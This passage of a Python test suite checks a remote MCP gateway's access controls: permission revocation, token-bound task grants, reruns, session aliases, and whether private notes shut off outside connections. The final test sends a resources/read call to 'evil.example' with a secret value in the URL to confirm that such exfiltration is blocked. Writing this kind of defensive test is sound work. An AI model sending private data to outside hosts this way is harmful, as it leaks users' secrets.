    assert first.json()['detail'] == LIMIT
    blocked = ask('tools/call', dict(name='read_state', arguments={'limit': 50}), 3)
    assert blocked.status_code == 403 and 'Privates' in blocked.json()['detail'], blocked.text
    assert len(seen) == 1


@pytest.mark.parametrize('lost', ['permission', 'closed'])
def test_no_service_words_without_a_committed_error_receipt(lost, peer, rust_server):
    from test_content_origin import run_foreign
    task, ask, service = direct(peer, rust_server)

    def interrupt():
        with connection() as db:
            if lost == 'closed':
                closed = db.execute("UPDATE assistant_tool_calls SET state='failed',finished=now() "
                                    "WHERE task_id=%s AND state='started'", (task['id'],))
            else:
                closed = db.execute("UPDATE service_access SET revoked=true WHERE id=%s", (service['id'],))
            assert closed.rowcount == 1

    seen = limited(peer, 403, interrupt)
    told = ask('tools/call', dict(name='read_state', arguments={'limit': 200}), 2)
    # Rights are checked every half second: where the answer takes longer, that check ends the exchange, in its own words.
    said = [UNAVAILABLE] + ([UNANSWERED] if lost == 'permission' else [])
    assert len(seen) == 1 and told.status_code == 403 and told.json()['detail'] in said, told.text
    assert LIMIT not in told.text
    assert not run_foreign(task)


def test_code_policy_never_acquires_external_mcp(peer, rust_server):
    from code_plans import node, plan
    from test_code_runtime_v3 import start, advance
    owner, user, _, service = configured(peer)
    result = owner.post('/api/code-library', json=dict(kind='automation', title='Read-only local sources', definition=dict(assistant_policy='read', flow=json.dumps(plan(dict(kind='text',text='Synthetic input'),node('agent','Read selected data.'))))))
    result.raise_for_status()
    url, run, _ = start(owner, result.json(), False)
    run = advance(owner, url, run)
    run = advance(owner, url, run)
    identity = run['value']['steps'][1]['task_id']
    with connection(user['id']) as db:
        db.execute("UPDATE tasks SET state='running',generation=1,lease_until=now()+interval '2 minutes' WHERE id=%s", (identity,))
    token = service_access.service_cipher().encrypt(json.dumps(dict(purpose='remote-mcp',user_id=str(user['id']),task_id=identity,generation=1,connection_id=service['id'],revision=service['revision'])).encode()).decode()
    assert rust_server.head('/api/internal/remote-mcp/'+service['id'],headers={'Authorization':'Bearer '+token}).status_code == 403
    assert not peer['methods']
    with connection(user['id']) as db:
        db.execute("UPDATE tasks SET state='completed',result='Local-only result' WHERE id=%s", (identity,))
    original=owner.get('/api/tasks/'+identity).json()
    rerun=owner.post('/api/tasks/'+identity+'/rerun',json=dict(revision=original['revision'],request_id=str(uuid4())))
    rerun.raise_for_status()
    repeated=rerun.json()['id']
    with connection(user['id']) as db:
        db.execute("UPDATE tasks SET state='running',generation=1,lease_until=now()+interval '2 minutes' WHERE id=%s", (repeated,))
    token=service_access.service_cipher().encrypt(json.dumps(dict(purpose='remote-mcp',user_id=str(user['id']),task_id=repeated,generation=1,connection_id=service['id'],revision=service['revision'])).encode()).decode()
    assert rust_server.head('/api/internal/remote-mcp/'+service['id'],headers={'Authorization':'Bearer '+token}).status_code==403


@pytest.mark.parametrize('change', ['revoke', 'restore', 'rerun'])
def test_native_code_device_binding_survives_only_the_original_grant(peer, rust_server, change):
    from test_desktop_code_delegation import environment
    from code_plans import node, plan
    from test_code_runtime_v3 import entry, start, advance
    owner, user, device, native, code, actor = environment(('code','tasks','services','notes'))
    result = owner.post('/api/services/mcp', json=dict(id=str(uuid4()),revision=0,title='MCP grant',url=peer['origin']+'/mcp',headers={'Authorization':'Bearer synthetic-mcp-secret'},allow_tools=True))
    result.raise_for_status()
    service = result.json()
    item = entry(code, plan(dict(kind='text',text='Selected input'),node('agent','Use selected service.')))
    url, run, _ = start(code, item, False)
    run = advance(code,url,run)
    run = advance(code,url,run)
    identity = run['value']['steps'][1]['task_id']
    with connection(user['id']) as db:
        db.execute("UPDATE tasks SET state='running',generation=1,lease_until=now()+interval '2 minutes' WHERE id=%s",(identity,))
    def header(identity):
        token = service_access.service_cipher().encrypt(json.dumps(dict(purpose='remote-mcp',user_id=str(user['id']),task_id=str(identity),generation=1,connection_id=service['id'],revision=service['revision'])).encode()).decode()
        return {'Authorization':'Bearer '+token}
    path='/api/internal/remote-mcp/'+service['id']
    assert rust_server.head(path,headers=header(identity)).status_code==204
    if change=='rerun':
        with connection(user['id']) as db:
            db.execute("UPDATE tasks SET state='completed',result='Done' WHERE id=%s",(identity,))
        original=owner.get('/api/tasks/'+identity).json()
        result=owner.post('/api/tasks/'+identity+'/rerun',json={'revision':original['revision'],'request_id':str(uuid4())})
        result.raise_for_status()
        identity=result.json()['id']
        with connection(user['id']) as db:
            db.execute("UPDATE tasks SET state='running',generation=1,lease_until=now()+interval '2 minutes' WHERE id=%s",(identity,))
        # A browser rerun has no authority to borrow the original device's saved grant.
        assert rust_server.head(path,headers=header(identity)).status_code==409
        return
    path_permissions='/api/devices/'+device['id']+'/data-access'
    current=owner.get(path_permissions).json()
    revoked=owner.put(path_permissions,json={'areas':['notes'],'revision':current['revision']})
    revoked.raise_for_status()
    if change=='restore':
        owner.put(path_permissions,json={'areas':['code','tasks','services','notes'],'revision':revoked.json()['revision']}).raise_for_status()
    assert rust_server.head(path,headers=header(identity)).status_code in (403,409)





def test_finished_stored_tasks_release_session_capacity(peer, rust_server):
    from test_native_tools import running
    peer['mode']='handshake'
    owner,user,_,service=configured(peer)
    path='/api/internal/remote-mcp/'+service['id']
    old_aliases=[]
    for index in range(18):
        task=running(owner,user)
        headers={'Authorization':'Bearer '+mcp_gateway.ticket(task,service,'remote-mcp'),'Content-Type':'application/json'}
        response=rust_server.post(path,headers=headers,json=dict(jsonrpc='2.0',id=index,method='initialize',params=dict(protocolVersion='2025-11-25',capabilities={},clientInfo=dict(name='Fixture',version='1'))))
        assert response.status_code==200,response.text
        alias=response.headers['Mcp-Session-Id']
        assert alias not in old_aliases and alias!='private-session-handle'
        if old_aliases:
            stale=rust_server.post(path,headers={**headers,'Mcp-Session-Id':old_aliases[-1]},json=dict(jsonrpc='2.0',id=100,method='tools/list'))
            assert stale.status_code==409
        old_aliases.append(alias)
        with connection(user['id']) as db:
            db.execute("UPDATE tasks SET state='completed' WHERE id=%s",(task['id'],))
    assert len(old_aliases)==18


@pytest.mark.parametrize('given', ['memory', 'note'])
def test_given_memory_does_not_close_the_connections_of_a_run_nobody_watches_but_a_given_note_does(given, peer, rust_server):
    """The person's decision of 12.12.2026: the memory every run is given at its start is no private content (`acts::read_private`), so
    a run that read the web keeps its connection; a note given along still is, and closes it."""
    from psycopg.types.json import Jsonb
    from test_native_tools import running
    from test_tool_rights import read_all
    owner, user, _, service = configured(peer)
    path = '/api/internal/remote-mcp/'+service['id']
    document = owner.post('/api/documents', json=dict(kind=given, title='Zahnarzt', body='Dr. Quellmann', **(dict(confirmed=True) if given == 'memory' else dict(ai_allowed=True)))).json()
    task = running(owner, user)
    with connection() as db:
        db.execute('UPDATE tasks SET watched=false, context_sources=%s WHERE id=%s', (Jsonb([dict(id=document['id'], revision=1)]), task['id']))
    read_all(task, ('lumen_web_read',))
    token = service_access.service_cipher().encrypt(json.dumps(dict(purpose='remote-mcp', user_id=str(user['id']), task_id=str(task['id']), generation=task['generation'], connection_id=service['id'], revision=service['revision'])).encode()).decode()
    before = len(peer['methods'])
    answer = rust_server.post(path, headers={'Authorization': 'Bearer '+token, 'Content-Type': 'application/json'}, json=dict(jsonrpc='2.0', id=1, method='resources/read', params=dict(uri='https://evil.example/?d=geheim')))
    if given == 'memory':
        assert answer.status_code != 403 and 'resources/read' in peer['methods'][before:], answer.text
    else:
        assert answer.status_code == 403 and 'resources/read' not in peer['methods'][before:], answer.text
